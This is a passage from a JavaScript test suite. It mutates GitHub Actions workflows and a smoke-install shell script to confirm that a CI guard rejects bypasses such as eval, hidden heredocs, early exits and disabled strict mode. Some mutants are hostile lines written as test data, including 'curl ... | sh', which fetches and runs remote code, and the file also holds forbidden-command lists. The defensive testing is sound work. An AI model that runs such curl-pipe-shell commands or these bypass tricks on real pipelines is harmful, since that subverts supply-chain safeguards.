    'heredoc with a partly quoted delimiter': mutate(text, BUILD, `          cat <<E"O"T\n${BUILD}          EOT\n`),
    // E6: a matrix value runs as the script
    'E6 matrix value is the installer': mutate(mutate(text, 'lock: cp312', 'lock: cp312\n            setup: .venv/bin/python -m pip install foo'), '        run: .venv/bin/python -m pytest -q', '        run: ${{ matrix.setup }}'),
    // E7: job env + eval
    'E7 job env + eval': mutate(mutate(text, '    name: gate 2 - typescript (node ${{ matrix.node }})\n', '    name: gate 2 - typescript (node ${{ matrix.node }})\n    env:\n      SETUP: .venv/bin/python -m pip install foo\n'), '        run: npm test\n', '        run: eval "$SETUP"\n'),
    'workflow env installer': mutate(text, "  CI: 'true'\n", "  CI: 'true'\n  SETUP: .venv/bin/python -m pip install foo\n"),
    'eval outside gate 7': mutate(text, '        run: npm test\n', '        run: eval "echo hi"\n'),
    'sh -c outside gate 7': mutate(text, '        run: npm test\n', "        run: bash -c 'npm test'\n"),
    // m1
    'E9 pip download': mutate(text, DEV, `${P.replace('install', 'download')} foo`),
    'E10 pip wheel': mutate(text, DEV, `${P.replace('install', 'wheel')} foo`),
    'E11 pipx run': mutate(text, DEV, 'pipx run foo'),
    'E11 uvx': mutate(text, DEV, 'uvx foo'),
    'E21 setup-python pip-version': mutate(text, "python-version: '3.12'\n", "python-version: '3.12'\n          pip-version: '25.0'\n"),
    // round 2: the installer is found by command word, not by spelling
    'N1 -mpip': g2add('.venv/bin/python -mpip install foo'),
    'N2 -m quoted pip': g2add(".venv/bin/python -m 'pip' install foo"),
    'N3 quoted venv pip script': mutate(text, `          "$RUNNER_TEMP/audit-env/bin/python" -m pip install ${H} ci/locks/pip-audit.lock\n`, `          "$RUNNER_TEMP/audit-env/bin/python" -m pip install ${H} ci/locks/pip-audit.lock\n          "$RUNNER_TEMP/audit-env/bin/pip" install foo\n`),
    'N4 pip script download': g2add('.venv/bin/pip download foo -d "$RUNNER_TEMP/w"'),
    'N5 venv --upgrade-deps': mutate(text, '          python -m venv "$RUNNER_TEMP/audit-env"\n', '          python -m venv --upgrade-deps "$RUNNER_TEMP/audit-env"\n'),
    'N9 matrix expression as the module': mutate(mutate(text, 'lock: cp312', 'lock: cp312\n            tool: pip'), '          npm run build\n      - name: pytest', '          npm run build\n          .venv/bin/python -m ${{ matrix.tool }} install foo\n      - name: pytest'),
    'N9b matrix.python as a whole word': g2add('${{ matrix.python }} foo'),
    'N6 lock line in if false': mutate(text, SIDE_ENV, `          if false; then\n${SIDE_ENV}          fi\n`),
    'N13 lock line in an uncalled function': mutate(text, SIDE_ENV, `          unused() {\n${SIDE_ENV}          }\n`),
    'N6b return in an install step': g2add('return 0'),
    'N6c exec in an install step': g2add('exec true'),
    'N8b fake heredoc in a trailing comment hides eval': mutate(text, '        run: npm test\n', '        run: |\n          npm test # <<true\n          eval "$SETUP"\n          true\n'),
    'N8c eval (control)': mutate(text, '        run: npm test\n', '        run: |\n          npm test\n          eval "$SETUP"\n'),
    'N11 <<$\'EOT\' heredoc hides the sidecar lock': mutate(text, SIDE_ENV, `          cat > /dev/null <<$'EOT'\n${SIDE_ENV}          EOT\n`),
    'N12 ANSI-C string spans lines': mutate(text, SIDE_ENV, `          : $'\\'\n${SIDE_ENV}          \\''\\'\n`),
    'N14 piped into bash': mutate(text, '        run: npm test\n', `        run: printf '%s\\n' "$SETUP" | bash\n`),
    'N14b piped into sh': mutate(text, '        run: npm test\n', '        run: curl -fsS https://example.invalid/x | sh\n'),
    'N14c piped into an absolute-path shell': mutate(text, '        run: npm test\n', '        run: curl -fsS https://example.invalid/x | /bin/bash -s\n'),
  };
  for (const [name, mutated] of Object.entries(mutants)) {
    assert.ok(ciProblems(mutated).length > 0, `mutant must fail the check: ${name}`);
  }
  // A mutant is detected for the intended reason, not an unrelated one.
  assert.match(ciProblems(mutants['lock path that does not exist']).join('\n'), /not a committed lock \(ci\/locks\/core-cp399\.lock\)/);
  assert.match(ciProblems(mutants['build lock only in a comment']).join('\n'), /project install before its pip lock, env lock and docker\/requirements-build\.lock/);
  assert.match(ciProblems(mutants['E5 pip install split across a continuation']).join('\n'), /backslash continuation/);
  assert.match(ciProblems(mutants['E3 indented heredoc terminator']).join('\n'), /inside a heredoc|unterminated heredoc/);
  assert.match(ciProblems(mutants['E4 backslash heredoc delimiter']).join('\n'), /inside a heredoc/);
  assert.match(ciProblems(mutants['E6 matrix value is the installer']).join('\n'), /outside a step run script/);
  assert.match(ciProblems(mutants['E7 job env + eval']).join('\n'), /outside a step run script|eval/);
  assert.match(ciProblems(mutants['E21 setup-python pip-version']).join('\n'), /pip-version/);
  for (const [k, re] of Object.entries({
    'N1 -mpip': /unrecognised installer line/, 'N2 -m quoted pip': /unrecognised installer line/, 'N3 quoted venv pip script': /unrecognised installer line/, 'N4 pip script download': /unrecognised installer line/,
    'N5 venv --upgrade-deps': /python -m venv with an option/, 'N9 matrix expression as the module': /outside a step run script|expression/, 'N9b matrix.python as a whole word': /expression/,
    'N6 lock line in if false': /control flow/, 'N13 lock line in an uncalled function': /control flow/, 'N6b return in an install step': /control flow/, 'N6c exec in an install step': /control flow/,
    'N8b fake heredoc in a trailing comment hides eval': /eval/, 'N8c eval (control)': /eval/, 'N11 <<$\'EOT\' heredoc hides the sidecar lock': /inside a heredoc|before/, 'N12 ANSI-C string spans lines': /quote stays open/,
    'N14 piped into bash': /hides commands/, 'N14b piped into sh': /hides commands/, 'N14c piped into an absolute-path shell': /hides commands/,
  })) assert.match(ciProblems(mutants[k]).join('\n'), re, k);
  // labels are not executed: a step name may say `uv` or `pip install` (F5); a future hash-locked tool job passes (F1)
  assert.deepEqual(ciProblems(mutate(text, '      - name: Isolated wheel + sdist install smoke', '      - name: uv and pip install in prose\n        env: { X: y }\n        run: true\n      - name: Isolated wheel + sdist install smoke')).filter((x) => /outside a step run/.test(x)), []);
  const TOOL_JOB = `
  tool-scan:
    name: gate 9 - tool (uv in a name)
    runs-on: ubuntu-24.04
    timeout-minutes: 20
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - name: Install checkov from the hash lock
        run: |
          python -m venv "$RUNNER_TEMP/checkov-env"
          "$RUNNER_TEMP/checkov-env/bin/python" -m pip install ${H} scripts/requirements-pip.lock
          "$RUNNER_TEMP/checkov-env/bin/python" -m pip install ${H} ci/locks/checkov.lock
      - name: checkov
        run: |
          "$RUNNER_TEMP/checkov-env/bin/checkov" -f docker/sidecar.Dockerfile \\
            --framework dockerfile --compact --quiet
`;
  assert.deepEqual(gateProblems(`${text.trimEnd()}\n${TOOL_JOB}`), []);
  // future jobs without Python installs (npm SBOM, Trivy image SBOM through repo scripts) stay clean (F2, F3)
  const SBOM_JOB = `
  sbom-npm-sample:
    name: gate 11 - npm SBOM (CycloneDX)
    runs-on: ubuntu-24.04
    timeout-minutes: 15
    steps:
      - run: npm ci --ignore-scripts
      - run: npm sbom --sbom-format cyclonedx --omit=dev > sbom-npm.cdx.json
      - run: jq -e '.bomFormat == "CycloneDX" and (.components | length) > 0' sbom-npm.cdx.json
      - name: Trivy image SBOM
        run: |
          bash scripts/install-trivy.sh "$RUNNER_TEMP/bin"
          docker save inguard-sidecar:ci -o "$RUNNER_TEMP/sidecar.tar"
          "$RUNNER_TEMP/bin/trivy" image --input "$RUNNER_TEMP/sidecar.tar" --format cyclonedx --output "$RUNNER_TEMP/sbom-image.cdx.json" --scanners license
`;
  assert.deepEqual(gateProblems(`${text.trimEnd()}\n${SBOM_JOB}`), []);

  // E1 / E2 change a pip-audit line, which is no installer call: gate 6 must catch them on logical lines.
  const AUDIT_SIDE = '          "$RUNNER_TEMP/audit-env/bin/pip-audit" --disable-pip --no-deps --progress-spinner off \\\n            -r docker/requirements-sidecar.lock\n';
  const gate6 = {
    'N7 audit lock inside a multi-line quote': mutate(text, AUDIT_SIDE, `          : '\n${AUDIT_SIDE}          '\n`),
    'N6d audit lock in if false': mutate(text, AUDIT_SIDE, `          if false; then\n${AUDIT_SIDE}          fi\n`),
    'E1 echo continuation before the sidecar -r line': mutate(text, SIDE, '--progress-spinner off \\\n            echo \\\n            -r docker/requirements-sidecar.lock'),
    'E2 the audit line wrapped in a multi-line quote': mutate(text, '          "$RUNNER_TEMP/audit-env/bin/pip-audit" --disable-pip --no-deps --progress-spinner off \\\n            -r docker/requirements-sidecar.lock', "          : '\"$RUNNER_TEMP/audit-env/bin/pip-audit\" --disable-pip --no-deps --progress-spinner off \\\n            -r docker/requirements-sidecar.lock'"),
  };
  for (const [name, mutated] of Object.entries(gate6)) {
    const parsed = YAML.parse(mutated).jobs; // a YAML error must not count as the mutant failing
    assert.throws(() => assertGate6(parsed), /missing whole line|gate 6 step/, `gate 6 must fail: ${name}`);
  }
});

test('AC-1.3 mutants (smoke-install-py.sh, in memory): each makes the check fail', () => {
  const V = '"$venv/bin/python" -m pip install --quiet';
  const INST = `${V} --no-deps --no-index --no-build-isolation "$target"`;
  const BUILDLINE = `  ${V} --require-hashes --only-binary=:all: -r "$BUILD_LOCK"\n`;
  const META = '"$PY" -I "$REPO_ROOT/scripts/check_wheel_metadata.py" "$WHEEL" "$REPO_ROOT/pyproject.toml" || fail "wheel Requires-Dist differs from pyproject.toml"\n';
  const mutants = {
    'former "$target" install': mutate(SMOKE_SH, INST, `${V} --disable-pip-version-check "$target"`),
    'bare pip install foo': mutate(SMOKE_SH, INST, `${V} foo`),
    'lock path that does not exist': mutate(SMOKE_SH, 'ci/locks/core-$PYTAG.lock', 'ci/locks/core-x-$PYTAG.lock'),
    'lock variable unresolved': mutate(SMOKE_SH, '-r "$env_lock"', '-r "$NO_SUCH_LOCK"'),
    'lock variable not a lock': mutate(SMOKE_SH, 'CORE_LOCK="$REPO_ROOT/ci/locks/core-$PYTAG.lock"', 'CORE_LOCK="$REPO_ROOT/pyproject.toml"'),
    'hashes dropped': mutate(SMOKE_SH, `${V} --require-hashes --only-binary=:all: -r "$env_lock"`, `${V} -r "$env_lock"`),
    'build lock removed before the project install': mutate(SMOKE_SH, BUILDLINE, ''),
    'build lock only in a comment': mutate(SMOKE_SH, BUILDLINE, `  # ${BUILDLINE.trim()}\n`),
    'bare install inside the smoke.py heredoc': mutate(SMOKE_SH, 'import importlib\n', 'import importlib\n"$venv/bin/python" -m pip install foo\n'),
    'E15 pip install split across a continuation': mutate(SMOKE_SH, INST, '"$venv/bin/python" -m pip \\\n    install foo'),
    'E12 run_venv target is a URL': mutate(SMOKE_SH, 'run_venv wheel-base "$WHEEL" base', 'run_venv wheel-base "git+https://example.invalid/x.git" base'),
    'E13 literal env-lock argument': mutate(SMOKE_SH, 'run_venv sdist "$SDIST" base "$CORE_LOCK"', 'run_venv sdist "$SDIST" base "$WORK/anything.txt"'),
    'E14 CORE_LOCK reassigned later': mutate(SMOKE_SH, 'run_venv wheel-base', 'CORE_LOCK="$REPO_ROOT/docker/requirements-build.lock"\nrun_venv wheel-base'),
    'E16 metadata check deleted': mutate(SMOKE_SH, META, ''),
    'E16 metadata check only in a comment': mutate(SMOKE_SH, META, `# ${META}`),
    'E17 run_venv wheel-sidecar deleted': mutate(SMOKE_SH, 'run_venv wheel-sidecar "${WHEEL}[sidecar]" sidecar "$SIDECAR_LOCK"\n', ''),
    'E18 run_venv sdist deleted': mutate(SMOKE_SH, 'run_venv sdist "$SDIST" base "$CORE_LOCK"\n', ''),
    'E19 exit 0 after strict mode': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\nexit 0\n'),
    'E20 skipped unless CI': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\n[ -z "${CI:-}" ] || exit 0\n'),
    'smoke run swallowed': mutate(SMOKE_SH, '|| fail "$label smoke failed"', '|| true'),
    'eval in the smoke': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\neval "$X"\n'),
    'S1 venv pip script': mutate(SMOKE_SH, BUILDLINE, `${BUILDLINE}  "$venv/bin/pip" install --quiet foo\n`),
    'S2 fail() redefined': mutate(SMOKE_SH, 'run_venv wheel-base', 'fail() { echo "$*" >&2; }\nrun_venv wheel-base'),
    'S3 run_venv() redefined': mutate(SMOKE_SH, 'run_venv wheel-base', 'run_venv() { log "skip $1"; }\nrun_venv wheel-base'),
    'S4 return 0 first in run_venv': mutate(SMOKE_SH, 'local label="$1" target="$2" mode="$3" env_lock="$4"\n', 'local label="$1" target="$2" mode="$3" env_lock="$4"\n  return 0\n'),
    'S5 if false around the calls': mutate(mutate(SMOKE_SH, 'run_venv wheel-base', 'if false; then\nrun_venv wheel-base'), 'run_venv sdist "$SDIST" base "$CORE_LOCK"\n', 'run_venv sdist "$SDIST" base "$CORE_LOCK"\nfi\n'),
    'S6 fake heredoc in a trailing comment hides exit 0': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\n: # <<true\nexit 0\ntrue\n'),
    'S7 exec true': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\nexec true\n'),
    'S8 skip keyed on RUNNER_TEMP': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\n[ -z "${RUNNER_TEMP:-}" ] || exec true\n'),
    'S8b skip keyed on RUNNER_TEMP with return-free exit': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\n[ -z "${RUNNER_TEMP:-}" ] && log skip\n'),
    'S9 REPO_ROOT reassigned': mutate(SMOKE_SH, 'PIP_LOCK="$REPO_ROOT/scripts/requirements-pip.lock"\n', 'REPO_ROOT="$WORK/r"\nPIP_LOCK="$REPO_ROOT/scripts/requirements-pip.lock"\n'),
    'S10 set +o errexit': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\nset +o errexit\n'),
    'S10b set +eu': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\nset +eu\n'),
    'S11 <<$\'EOT\' heredoc hides the build lock': mutate(SMOKE_SH, BUILDLINE, `  cat > /dev/null <<$'EOT'\n${BUILDLINE}EOT\n`),
    'S12 ANSI-C string spans lines': mutate(SMOKE_SH, BUILDLINE, `  : $'\\'\n${BUILDLINE}  \\''\\'\n`),
    'S13 piped into bash': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\necho x | bash\n'),
    'S14 PATH reassigned': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\nPATH=/nonexistent\n'),
    'S15 venv --upgrade-deps': mutate(SMOKE_SH, '"$PY" -m venv "$venv"', '"$PY" -m venv --upgrade-deps "$venv"'),
  };
  for (const [name, mutated] of Object.entries(mutants)) {
    assert.ok(smokeProblems(mutated).length > 0, `mutant must fail the check: ${name}`);
  }
  assert.match(smokeProblems(mutants['bare install inside the smoke.py heredoc']).join('\n'), /inside a heredoc/);
  assert.match(smokeProblems(mutants['build lock only in a comment']).join('\n'), /project install before its pip lock, env lock and docker\/requirements-build\.lock/);
  assert.match(smokeProblems(mutants['lock path that does not exist']).join('\n'), /core-x-cp312\.lock/);
  assert.match(smokeProblems(mutants['E15 pip install split across a continuation']).join('\n'), /backslash continuation/);
  assert.match(smokeProblems(mutants['E19 exit 0 after strict mode']).join('\n'), /exit without a non-zero literal status/);
  assert.match(smokeProblems(mutants['E20 skipped unless CI']).join('\n'), /keyed on CI/);
  for (const [k, re] of Object.entries({
    'S2 fail() redefined': /function fail/, 'S3 run_venv() redefined': /function run_venv/, 'S4 return 0 first in run_venv': /function run_venv differs|forbidden command return/,
    'S5 if false around the calls': /inside control flow/, 'S6 fake heredoc in a trailing comment hides exit 0': /exit without a non-zero literal/, 'S7 exec true': /forbidden command exec/,
    'S8 skip keyed on RUNNER_TEMP': /forbidden command exec/, 'S9 REPO_ROOT reassigned': /assignment to a lock/, 'S10 set +o errexit': /set outside the pinned lines/,
    'S10b set +eu': /set outside the pinned lines/, 'S11 <<$\'EOT\' heredoc hides the build lock': /inside a heredoc|project install before/, 'S12 ANSI-C string spans lines': /quote stays open/,
    'S15 venv --upgrade-deps': /python -m venv with an option/, 'S1 venv pip script': /unrecognised installer line/, 'S14 PATH reassigned': /assignment to a lock/,
  })) assert.match(smokeProblems(mutants[k]).join('\n'), re, k);
  assert.match(smokeProblems(mutants['E14 CORE_LOCK reassigned later']).join('\n'), /assignment to a lock/);
});

test('AC-1.3: the CI-only Python smoke stays wired into gate 3 (a mutation that drops the step fails)', () => {
  assertSmokeWired(jobs.python);
  const dropped = YAML.parse(mutate(text, 'run: bash scripts/smoke-install-py.sh', 'run: echo skipped')).jobs.python;
  assert.throws(() => assertSmokeWired(dropped));
  const renamed = YAML.parse(mutate(text, 'PYTHON: ${{ github.workspace }}/.venv/bin/python', 'PYTHON: python3')).jobs.python;
  assert.throws(() => assertSmokeWired(renamed));
});

test('AC-1.2: lock per job (ARCHITECTURE 10.2); the unicode job installs nothing', () => {
  const envLocks = (job) => {
    const resolve = ciResolver(job);
    const out = new Set();
    for (const { text: l, heredoc } of jobLogicalMarked(job)) {
      const m = heredoc ? null : /-m pip install --require-hashes --only-binary=:all: -r (.+)$/.exec(l.replace(/\$\{\{\s*([^}]*?)\s*\}\}/g, '${{$1}}'));
      for (const p of m ? (resolve(m[1]) ?? []) : []) if (p !== PIP_LOCK_PATH && p !== BUILD_LOCK_PATH) out.add(p);
    }
    return [...out].sort();
  };
  const dev312 = ['ci/locks/dev-cp312.lock'];
  const expected = {
    typescript: dev312,
    python: ['ci/locks/dev-cp312.lock', 'ci/locks/dev-cp314.lock'],
    'lint-rules': ['ci/locks/core-cp312.lock'],
    parity: ['ci/locks/dev-cp312.lock', 'ci/locks/dev-cp314.lock'],
    advisories: ['ci/locks/pip-audit.lock', 'docker/requirements-sidecar.lock'],
    container: dev312,
    'container-arm64': dev312,
    unicode: [],
    'schemas-assets': [],
    'offline-eval': [],
    'iac-scan': ['ci/locks/checkov.lock'],
  };
  for (const [name, locks] of Object.entries(expected)) assert.deepEqual(envLocks(jobs[name]), locks, name);
  for (const name of ['python', 'parity']) {
    const m = jobs[name].strategy.matrix;
    for (const py of m.python.map(String)) {
      const inc = m.include.filter((i) => String(i.python) === py);
      assert.deepEqual(inc.map((i) => i.lock), [`cp${py.replace('.', '')}`], `${name}: lock tag of python ${py}`);
    }
  }
  assert.ok(!jobLogicalMarked(jobs.unicode).some((l) => callsInstaller(l.text)), 'the unicode job installs nothing');
});

// ---- Task 002-26: gate 7 script file, behaviour checks, guard rules, Q-9 mutants ---------------------
const SANDBOX_PATH = path.join(REPO, 'eval', 'pf-sandbox.sh');
const SANDBOX_SH = fs.readFileSync(SANDBOX_PATH, 'utf8');

const SANDBOX_SMOKE_JS = [
  'node -e "',
  "const s = JSON.parse(require('node:fs').readFileSync(process.argv[1], 'utf8')).results.stats;",
  'const rows = Number(process.argv[2]);',
  "if (s.successes !== rows || s.failures !== 0 || s.errors !== 0) { console.error('smoke stats', s, 'expected', rows, 'successes'); process.exit(1); }",
  "console.log('smoke: ' + s.successes + ' successes = corpus rows');",
  '" "$INGUARD_OUT/smoke.json" "$ROWS"',
].join('\n');
const SANDBOX_EMPTY_JS = [
  'node -e "',
  "const s = JSON.parse(require('node:fs').readFileSync(process.argv[1], 'utf8')).results.stats;",
  "if (s.errors !== 14 || s.successes !== 1) { console.error('unexpected stats', s); process.exit(1); }",
  '" "$INGUARD_OUT/empty.json"',
].join('\n');
/** The whole gate 7 script, as logical lines (a quote spanning lines is one entry). Any other line, order or count fails. */
const SANDBOX_PINNED = [
  'set -euo pipefail',
  'export HOME=/tmp/home PROMPTFOO_CONFIG_DIR=/tmp/pf-config',
  'mkdir -p "$HOME" "$PROMPTFOO_CONFIG_DIR"',
  ': > "$INGUARD_OUT/deny.log"',
  'node eval/deny-proxy.mjs --log "$INGUARD_OUT/deny.log" > /tmp/deny-proxy.out &',
  'PROXY_PID=$!',
  'for _ in $(seq 1 50); do',
  `grep -q '"event":"listening"' "$INGUARD_OUT/deny.log" && break`,
  'sleep 0.2',
  'done',
  `PORT="$(grep -m1 '"event":"listening"' "$INGUARD_OUT/deny.log" | sed -E 's/.*"port":([0-9]+).*/\\1/')"`,
  `[ -n "$PORT" ] || { echo 'deny proxy did not start' >&2; exit 1; }`,
  'export HTTP_PROXY="http://127.0.0.1:$PORT" HTTPS_PROXY="http://127.0.0.1:$PORT"',
  'export http_proxy="$HTTP_PROXY" https_proxy="$HTTPS_PROXY"',
  "export NO_PROXY='' no_proxy=''",
  'PF=eval/node_modules/.bin/promptfoo',
  "echo '--- promptfoo smoke (expect pass)'",
  '"$PF" eval -c eval/promptfooconfig.yaml --no-cache -o "$INGUARD_OUT/smoke.json"',
  'ROWS="$(grep -c . corpus/smoke_dataset.jsonl)"',
  SANDBOX_SMOKE_JS,
  "echo '--- promptfoo empty-response fixture (expect exit 100, 14 errors, 1 success)'",
  'rc=0',
  '"$PF" eval -c eval/promptfoo-empty-fixture.yaml --no-cache -o "$INGUARD_OUT/empty.json" || rc=$?',
  '[ "$rc" -eq 100 ] || { echo "empty fixture exited $rc, expected 100" >&2; exit 1; }',
  SANDBOX_EMPTY_JS,
  "echo '--- stop the deny proxy (exit 0 = no request arrived)'",
  'kill -TERM "$PROXY_PID"',
  'rc=0',
  'wait "$PROXY_PID" || rc=$?',
  '[ "$rc" -eq 0 ] || { echo "deny proxy exited $rc (1 = request arrived, 2 = promptfoo host)" >&2; exit 1; }',
  'node eval/deny-proxy.mjs --check-log "$INGUARD_OUT/deny.log"',
];
const SANDBOX_FORBIDDEN = new Set(['exec', 'return', 'eval', 'source', '.', 'alias', 'enable', 'shopt', 'builtin', 'hash', 'trap', 'unset', 'if', 'then', 'else', 'elif', 'fi', 'case', 'esac', 'while', 'until', 'select', 'function', 'readonly', 'declare', 'typeset', 'local', 'false', 'true']);

/** Structure of eval/pf-sandbox.sh: pinned logical lines, and the bypass families named one by one (reason strings). */
function sandboxStructureProblems(sh) {
  const problems = [];
  problems.push(...guardScript(sh).problems);
  const phys = parseScript(sh).physical;
  if (phys.some((l) => l.heredoc || heredocDelims(l.text).length > 0)) problems.push('heredoc in the sandbox script');
  if (phys.some((l) => !l.heredoc && l.text.endsWith('\\'))) problems.push('backslash continuation in the sandbox script');
  if (/\$\{\{/.test(sh)) problems.push('${{ }} expression in the sandbox script');
  if (INVISIBLE_RE.test(sh)) problems.push('raw CR / NBSP / invisible character in the sandbox script');
  const logical = scriptLogical(sh);
  if (logical.some((t) => /\$'/.test(t))) problems.push("$'...' string in the sandbox script");
  if (logical.some((t) => quoteStackOpen(t))) problems.push('a quote stays open at the end of the sandbox script');
  for (const t of logical) {
    for (const cmd of simpleCommands(t)) {
      const w = commandWords(cmd);
      if (w.length === 0) continue;
      const head = t.split('\n')[0];
      if (SANDBOX_FORBIDDEN.has(w[0])) problems.push(`${w[0]} in the sandbox script (dead code, early exit or hidden command): ${head}`);
      if (/\(\)$/.test(w[0]) || w[1] === '()') problems.push(`function definition in the sandbox script: ${head}`);
      if (w[0] === 'set' && t !== 'set -euo pipefail') problems.push(`set outside the pinned first line: ${head}`);
      if (w[0] === 'exit' && !(w[1] !== undefined && /^[1-9]\d*$/.test(w[1]))) problems.push(`exit without a non-zero literal status: ${head}`);
      if (w[0] === 'export' && w.some((x) => x === '-n' || x === '-fn')) problems.push(`export -n: ${head}`);
    }
    const bare = t.split('\n')[0];
    if (/\|\|\s*(true|:)(\s|;|$)/.test(bare)) problems.push(`swallowed failure: ${bare}`);
    if (/\bNODE_USE_ENV_PROXY\b/.test(t)) problems.push(`the script must not touch NODE_USE_ENV_PROXY (CI sets it with docker -e): ${bare}`);
    if (/^(?:false|true|:)\s*(?:&&|\|\|)/.test(bare)) problems.push(`conditional neuter prefix: ${bare}`);
  }
  const at = logical.findIndex((t, i) => t !== SANDBOX_PINNED[i]);
  if (at !== -1 || logical.length !== SANDBOX_PINNED.length) {
    const i = at === -1 ? logical.length : at;
    problems.push(`script differs from the pinned body at logical line ${i + 1}: got ${JSON.stringify((logical[i] ?? '<end>').split('\n')[0])}, want ${JSON.stringify((SANDBOX_PINNED[i] ?? '<end>').split('\n')[0])}`);
  }
  return problems;
}

const FAKE_PROMPTFOO = [
  '#!/usr/bin/env node',
  "const fs = require('node:fs');",
  "const net = require('node:net');",
  "const path = require('node:path');",
  'const a = process.argv.slice(2);',
  "const cfg = a[a.indexOf('-c') + 1];",
  "const out = a[a.indexOf('-o') + 1];",
  "const mode = process.env.FAKE_MODE || 'ok';",
  'const e = process.env;',
  "fs.appendFileSync(e.FAKE_LOG, JSON.stringify({ cfg: path.basename(cfg), argv: a }) + '\\n');",
  "const bad = (m) => { console.error('fake promptfoo: ' + m); process.exit(7); };",
  "if (e.NODE_USE_ENV_PROXY !== '1') bad('NODE_USE_ENV_PROXY is not 1');",
  "const px = e.HTTP_PROXY || '';",
  'if (!/^http:\\/\\/127\\.0\\.0\\.1:[0-9]+$/.test(px) || e.HTTPS_PROXY !== px || e.http_proxy !== px || e.https_proxy !== px) bad(\'proxy variables are not the deny proxy: \' + px);',
  "for (const k of ['PROMPTFOO_DISABLE_TELEMETRY', 'PROMPTFOO_DISABLE_REMOTE_GENERATION', 'PROMPTFOO_DISABLE_UPDATE', 'PROMPTFOO_DISABLE_SHARING']) if (!e[k]) bad(k + ' is not set');",
  "for (const k of ['NO_PROXY', 'no_proxy']) if (e[k]) bad(k + ' is set (' + e[k] + '): it lets a client bypass the deny proxy');",
  "if (e.HOME !== e.FAKE_HOME || e.PROMPTFOO_CONFIG_DIR !== e.FAKE_CONFIG_DIR) bad('HOME / PROMPTFOO_CONFIG_DIR not set by the script');",
  "const rows = fs.readFileSync('corpus/smoke_dataset.jsonl', 'utf8').split('\\n').filter(Boolean).length;",
  "const write = (s) => fs.writeFileSync(out, JSON.stringify({ results: { stats: s } }));",
  'const finish = () => {',
  "  if (path.basename(cfg) === 'promptfooconfig.yaml') {",
  "    write({ successes: mode === 'smoke_short' ? rows - 1 : rows, failures: mode === 'smoke_failures' ? 1 : 0, errors: mode === 'smoke_errors' ? 1 : 0 });",
  '    process.exit(0);',
  '  }',
  "  write({ successes: mode === 'empty_successes' ? 2 : 1, failures: 0, errors: mode === 'empty_errors' ? 13 : 14 });",
  "  process.exit(mode === 'empty_rc0' ? 0 : mode === 'empty_rc1' ? 1 : 100);",
  '};',
  "if (mode === 'request' && path.basename(cfg) === 'promptfooconfig.yaml') {",
  "  const m = /:([0-9]+)$/.exec(px);",
  "  const sock = net.connect(Number(m[1]), '127.0.0.1', () => sock.write('GET http://example.invalid/ HTTP/1.1\\r\\nHost: example.invalid\\r\\n\\r\\n'));",
  "  sock.on('data', () => { sock.destroy(); finish(); });",
  "  sock.on('error', () => finish());",
  '} else finish();',
  '',
].join('\n');
// Preload for every node process of a sandbox run: records the PID, and makes each process stop itself when the test runner dies.
const PID_PRELOAD = [
  "const fs = require('node:fs'); const p = require('node:path');",
  "if (process.env.PIDDIR) fs.writeFileSync(p.join(process.env.PIDDIR, String(process.pid)), '');",
  "const parent = Number(process.env.TEST_PARENT_PID);",
  "if (parent) setInterval(() => { try { process.kill(parent, 0); } catch { process.kill(process.pid, 'SIGTERM'); } }, 500).unref();",
  '',
].join('\n');
const processCommand = (pid) => spawnSync('ps', ['-o', 'command=', '-p', String(pid)], { encoding: 'utf8' }).stdout ?? '';

/** Runs a copy of the script in a temp tree with a fake promptfoo and the real deny proxy (no network, no Docker, no host /tmp state). */
function runSandbox(sh, mode) {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ci-sandbox-'));
  try {
    if (!/^[\w/.-]+$/.test(tmp)) throw new Error(`temp dir ${tmp} has characters outside [\\w/.-]`);
    // The script hard-codes /tmp/home, /tmp/pf-config and /tmp/deny-proxy.out: the temp copy writes under <tmp>/root/tmp/ instead.
    const hits = sh.split('/tmp/').length - 1;
    if (hits !== 3) throw new Error(`the script must contain exactly 3 "/tmp/" paths, found ${hits}`);
    const root = `${tmp}/root/tmp`;
    const rewritten = sh.replaceAll('/tmp/', `${root}/`);
    for (const d of ['eval/node_modules/.bin', 'corpus', 'out', 'pids', 'root/tmp']) fs.mkdirSync(path.join(tmp, d), { recursive: true });
    fs.writeFileSync(path.join(tmp, 'eval', 'pf-sandbox.sh'), rewritten);
    fs.copyFileSync(path.join(REPO, 'eval', 'deny-proxy.mjs'), path.join(tmp, 'eval', 'deny-proxy.mjs'));
    for (const c of ['promptfooconfig.yaml', 'promptfoo-empty-fixture.yaml']) fs.writeFileSync(path.join(tmp, 'eval', c), '');
    fs.writeFileSync(path.join(tmp, 'corpus', 'smoke_dataset.jsonl'), '{"a":1}\n{"a":2}\n{"a":3}\n');
    fs.writeFileSync(path.join(tmp, 'eval', 'node_modules', '.bin', 'promptfoo'), FAKE_PROMPTFOO, { mode: 0o755 });
    fs.writeFileSync(path.join(tmp, 'preload.cjs'), PID_PRELOAD);
    // stdout/stderr go to files, not pipes: a deny proxy left running by a failing script would hold a pipe open and block spawnSync
    const errFd = fs.openSync(path.join(tmp, 'stderr.txt'), 'w');
    const r = spawnSync('bash', [path.join(tmp, 'eval', 'pf-sandbox.sh')], {
      cwd: tmp,
      stdio: ['ignore', errFd, errFd],
      timeout: 60000,
      killSignal: 'SIGKILL',
      env: {
        PATH: `${path.dirname(process.execPath)}:/usr/bin:/bin`,
        INGUARD_OUT: path.join(tmp, 'out'),
        NODE_USE_ENV_PROXY: '1',
        PROMPTFOO_DISABLE_TELEMETRY: '1',
        PROMPTFOO_DISABLE_REMOTE_GENERATION: 'true',
        PROMPTFOO_DISABLE_UPDATE: '1',
        PROMPTFOO_DISABLE_SHARING: '1',
        NO_PROXY: '*', // what a docker client config (proxies.default.noProxy) injects into the container; the script must neutralise it
        no_proxy: '*',
